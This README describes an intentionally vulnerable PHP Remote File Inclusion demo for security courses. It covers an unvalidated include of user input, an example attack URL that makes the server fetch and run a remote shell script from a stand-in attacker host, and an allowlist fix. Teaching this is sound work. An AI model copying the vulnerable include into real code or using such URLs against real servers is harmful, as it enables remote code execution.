# RFI (Remote File Inclusion) Vulnerability Demo

A minimal, intentional **Remote File Inclusion (RFI)** demo for educational use (e.g. security courses).

## What is RFI?

**Remote File Inclusion** is when an application includes a file from a remote URL based on user input. If the input is not validated, an attacker can point the app to a script on their own server. When the server includes that URL, the remote script runs in the app's context, leading to arbitrary code execution.

## Files

| File | Purpose |
|------|--------|
| `vulnerable.php` | Vulnerable script: includes `$_GET['page']` without validation |
| `home.php` | Default page when `page` is not set or is safe |
| `payload.php` | Simulated attacker payload (shows that included PHP is executed) |

## Run the demo

### Option A: Docker Compose

```bash
docker compose up --build
```

Then open http://localhost:8888/vulnerable.php (and add `?page=payload.php` to see the payload).

### Option B: PHP built-in server

From this directory:

```bash
php -S localhost:8080
```

Then open:

- **Default page:**  
  http://localhost:8080/vulnerable.php  
  or  
  http://localhost:8080/vulnerable.php?page=home.php

- **Local "payload" (simulates included file):**  
  http://localhost:8080/vulnerable.php?page=payload.php  

  You should see the payload's output (time, PHP version, etc.), proving that the requested file was included and executed.

## Real RFI conditions

For **true** remote inclusion (including from another host), the PHP server must have:

- `allow_url_include = On` in `php.ini` (often **Off** by default)
- `allow_url_fopen = On` (usually On)

Then an attacker could use a URL like:

```
vulnerable.php?page=http://evil.example.com/shell.txt
```

and the server would fetch and execute the content from `evil.example.com`.

## Fix (secure coding)

- Do not include files based on user input.
- If you must choose among a fixed set of files, use an allowlist (e.g. a map from allowed names to file paths) and **never** use the raw input as a path or URL.

Example:

```php
$allowed = ['home' => 'home.php', 'about' => 'about.php'];
$page = $allowed[$_GET['page'] ?? ''] ?? 'home.php';
include(__DIR__ . '/' . $page);
```

## Disclaimer

For educational and authorized testing only. Do not use in production or on systems you are not allowed to test.
